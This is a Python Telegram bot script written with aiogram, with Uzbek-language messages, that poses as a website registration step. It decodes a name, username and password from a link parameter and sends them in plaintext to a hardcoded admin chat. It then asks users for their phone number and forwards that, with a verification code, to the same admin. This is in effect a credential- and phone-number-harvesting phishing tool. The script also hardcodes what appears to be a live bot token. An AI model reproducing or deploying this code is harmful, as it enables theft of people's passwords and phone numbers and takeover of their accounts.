import base64
import logging
import random
from aiogram import Bot, Dispatcher, types, executor

API_TOKEN = '8070350134:AAFKjnhj5lvQOFDj17VLIK6iyy1NCUn8dxQ'
ADMIN_ID = '6197258045'

logging.basicConfig(level=logging.INFO)
bot = Bot(token=API_TOKEN)
dp = Dispatcher(bot)

@dp.message_handler(commands=['start'])
async def start_handler(message: types.Message):
    args = message.get_args()
    if args:
        try:
            # Base64 shifrlashda ba'zi xatolarni to'g'rilash (padding)
            missing_padding = len(args) % 4
            if missing_padding:
                args += '=' * (4 - missing_padding)
            
            decoded = base64.b64decode(args).decode('utf-8')
            name, username, password = decoded.split(':')
            
            kb = types.ReplyKeyboardMarkup(resize_keyboard=True, one_time_keyboard=True)
            kb.add(types.KeyboardButton("📱 Telefon raqamni yuborish", request_contact=True))
            
            await message.answer(f"Assalomu alaykum, {name}!\n\nRo'yxatdan o'tishni yakunlash uchun raqamingizni yuboring.", reply_markup=kb)
            
            # Adminga
            await bot.send_message(ADMIN_ID, f"🔔 Yangi so'rov:\n👤 Ism: {name}\n🆔 User: {username}\n🔑 Parol: {password}")
        except Exception as e:
            logging.error(f"Xatolik: {e}")
            await message.answer("Xatolik: Ma'lumot formati noto'g'ri. Iltimos, saytdan qayta urinib ko'ring.")
    else:
        await message.answer("Xush kelibsiz! Iltimos, sayt orqali ro'yxatdan o'ting.")

@dp.message_handler(content_types=['contact'])
async def contact_handler(message: types.Message):
    phone = message.contact.phone_number
    verify_code = str(random.randint(10000, 99999)) # 5 xonali kod
    
    await message.answer(f"Sizning tasdiqlash kodingiz: {verify_code}\n\nUshbu kodni saytga kiriting.")
    
    # Adminga natija
    await bot.send_message(ADMIN_ID, f"✅ Kod berildi!\n📱 Raqam: {phone}\n🔢 Kod: {verify_code}")

if __name__ == '__main__':
    executor.start_polling(dp, skip_updates=True)